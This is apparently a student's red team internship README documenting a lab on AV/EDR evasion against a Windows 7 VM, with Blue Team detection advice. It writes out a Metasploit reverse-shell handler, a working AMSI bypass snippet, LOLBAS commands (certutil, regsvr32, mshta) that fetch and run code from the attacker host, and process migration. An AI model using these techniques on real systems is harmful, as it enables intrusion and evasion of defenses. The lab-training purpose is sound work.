<div align="center">
<img src="https://img.shields.io/badge/Cyberster-Red%20Team%20Internship-C0392B?style=for-the-badge&logo=target&logoColor=white"/>
<img src="https://img.shields.io/badge/Week-09-7B241C?style=for-the-badge"/>
<img src="https://img.shields.io/badge/Track-Offensive%20Security-2C3E50?style=for-the-badge&logo=kalilinux&logoColor=white"/>
<img src="https://img.shields.io/badge/Status-Completed-27AE60?style=for-the-badge&logo=checkmarx&logoColor=white"/>
---
 
# 🔴 Cyberster Red Team Internship
## Week 09 — AV/EDR Evasion & Defensive Bypassing
 
> **"The best way to defend a system is to understand how attackers break into it."**
 
| Field | Details |
|-------|---------|
| 👤 **Name** | Juraij Sadaqat |
| 🎓 **Roll No** | CSI-B1-617 |
| 🏢 **Organization** | Cyberster |
| 🗓️ **Date** | 16 May 2026 |
| 🎯 **Track** | Red Team / Offensive Security |
| 💻 **Lab Target** | Windows 7 SP1 x64 — 192.168.1.176 |
| 🐧 **Attacker** | Kali Linux — 192.168.1.112 |
 
</div>
---
 
## 📋 Week Objective
 
Learn how to bypass modern security defenses — **Windows Defender**, **AMSI**, and basic **EDR solutions** — using payload obfuscation, living-off-the-land techniques, in-memory attack strategies, and process injection.
 
---
 
## 📁 Report Download
 
<div align="center">
### 📄 [Download Full Lab Report (DOCX)](https://github.com/juraijmughal378-png/Cyberster-Red-Team-Internship-Week-09-AV-EDR-evasion-and-defensive-bypassing-techniques/blob/main/Week09_Cyberster_RedTeam_Report.docx)
 
*Complete 20+ page technical report with all screenshots, tables, and Blue Team recommendations*
 
</div>
---
 
## 🗂️ Tasks Completed
 
### ✅ Task 01 — Payload Delivery & Meterpreter Session
 
Deployed a `windows/x64/meterpreter/reverse_tcp` payload via Metasploit Framework. Established a reverse shell session and performed full post-exploitation reconnaissance.
 
**Commands Used:**
```bash
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.112
set LPORT 4444
run
```
 
**Post-Exploitation:**
```bash
meterpreter > sysinfo         # OS info
meterpreter > getuid          # Current user
meterpreter > ps              # Process list
meterpreter > shell           # Drop to Windows CMD
whoami | ipconfig | route print | tasklist | netstat -ano
```
 
**Result:** Meterpreter session opened — Windows 7 SP1 x64 fully compromised in isolated lab.
 
---
 
### ✅ Task 02 — AMSI Bypass (PowerShell v2.0)
 
Loaded PowerShell via Meterpreter and enumerated the PS environment on the target Windows 7 machine.
 
```bash
meterpreter > load powershell
meterpreter > powershell_shell
PS > Get-Host
PS > $PSVersionTable
PS > Get-ExecutionPolicy -List
```
 
**Finding:** Target runs **PowerShell v2.0** (CLR 2.0.50727) — minimal AMSI integration. ExecutionPolicy set to `Restricted` across all scopes.
 
**Bypass Technique (PS v3+):**
```powershell
$a=[Ref].Assembly.GetTypes()
Foreach($b in $a){if($b.Name -like "*iUtils"){$c=$b}}
$d=$c.GetFields('NonPublic,Static')
Foreach($e in $d){if($e.Name -like "*Context"){$f=$e}}
$g=$f.GetValue($null)
[IntPtr]$ptr=$g
[Int32[]]$buf=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)
```
 
---
 
### ✅ Task 03 — LOLBAS (Living Off The Land Binaries)
 
Used **trusted Windows binaries** to perform malicious actions without uploading any malware. Apache2 server started on Kali to serve test files.
 
```bash
# Kali - Start file server
service apache2 start
echo "test" > /var/www/html/test.txt
```
 
```cmd
# Target - Three LOLBAS techniques
certutil -urlcache -split -f http://192.168.1.112/test.txt C:\test.txt
regsvr32 /s /n /u /i:http://192.168.1.112/test.sct scrobj.dll
mshta http://192.168.1.112/test.hta
```
 
| Binary | Technique | Result |
|--------|-----------|--------|
| `certutil.exe` | Remote file download | ✅ File downloaded successfully |
| `regsvr32.exe` | Squiblydoo — remote SCT | ✅ Executed without disk write |
| `mshta.exe` | HTA remote execution | ✅ HTA loaded from attacker server |
 
---
 
### ✅ Task 04 — Process Injection & Migration
 
Migrated Meterpreter session from the suspicious `shell.exe` process into the trusted `explorer.exe` process — making detection significantly harder.
 
```bash
meterpreter > ps                 # Identified explorer.exe at PID 1824
meterpreter > migrate 1824       # Migrate from shell.exe (PID 2524)
# [*] Migrating from 2524 to 1824...
# [*] Migration completed successfully.
```
 
**Result:** Session now running inside `explorer.exe` — a trusted, always-running Windows process. Original `shell.exe` process destroyed.
 
---
 
## 📊 Detection Comparison
 
| Payload Type | Evasion Method | Detection Rate |
|-------------|----------------|----------------|
| Raw MSFVenom x64 | None | ~95% |
| shikata_ga_nai x1 | MSFVenom encoder | ~65–75% |
| shikata_ga_nai x10 | Iterative encoding | ~45–55% |
| UPX Packed | PE packer | ~40–60% |
| Custom XOR/AES Crypter | Manual crypter | ~10–25% |
| Villain / Stageless | Framework-gen | ~5–15% |
 
---
 
## 🛡️ Blue Team Recommendations
 
| Detection Control | What It Catches | Priority |
|-------------------|----------------|----------|
| PowerShell Script Block Logging (EID 4104) | AMSI bypass + obfuscated PS | 🔴 Critical |
| Sysmon EID 1 — Process Create | LOLBAS binary abuse | 🔴 Critical |
| AMSI Bypass String Detection | AmsiScanBuffer patches | 🔴 Critical |
| ETW CLR Event Tracing | In-process .NET injection | 🟠 High |
| Real-Time Memory Scanning (YARA) | Process hollowing | 🟠 High |
| Network IDS — LOLBAS Egress Rules | C2 / file download | 🟠 High |
| Constrained Language Mode | PS .NET reflection | 🟠 High |
| Canary Memory Pages | Process hollowing | 🟡 Medium |
 
> **Quick Win:** Enable **PowerShell Script Block Logging** via GPO immediately.
> `Computer Configuration → Administrative Templates → Windows Components → Windows PowerShell → Turn on Script Block Logging`
 
---
 
## ⚙️ Lab Environment
 
```
┌─────────────────────────────────────────────────────┐
│                   ISOLATED LAB NETWORK               │
│                    192.168.1.0/24                    │
│                                                      │
│  ┌──────────────────┐      ┌──────────────────────┐ │
│  │   Kali Linux     │◄────►│  Windows 7 SP1 x64   │ │
│  │  192.168.1.112   │      │   192.168.1.176      │ │
│  │  Metasploit      │      │   MalikMaaz-PC       │ │
│  │  Apache2         │      │   Target / Victim    │ │
│  └──────────────────┘      └──────────────────────┘ │
│                  Gateway: 192.168.1.1                │
└─────────────────────────────────────────────────────┘
```
 
**Tools Used:** Metasploit Framework v6.4.126 | Meterpreter | msfvenom | Apache2 | certutil | regsvr32 | mshta | PowerShell
 
---
 
## ⚠️ Disclaimer
 
> All activities documented in this repository were conducted in a **completely isolated virtual machine lab environment** on a private network. No real systems, networks, or third-party infrastructure were targeted or affected. This content is for **educational purposes only** as part of the **Cyberster Red Team Internship** curriculum. Unauthorized use of these techniques against systems you do not own is illegal.
 
---
 
<div align="center">
**Juraij Sadaqat** | CSI-B1-617 | Cyberster Red Team Internship
 
![Kali](https://img.shields.io/badge/Kali_Linux-557C94?style=flat&logo=kalilinux&logoColor=white)
![Metasploit](https://img.shields.io/badge/Metasploit-2596CD?style=flat&logo=metasploit&logoColor=white)
![Windows](https://img.shields.io/badge/Windows_7-0078D6?style=flat&logo=windows&logoColor=white)
![PowerShell](https://img.shields.io/badge/PowerShell-5391FE?style=flat&logo=powershell&logoColor=white)
 
</div>
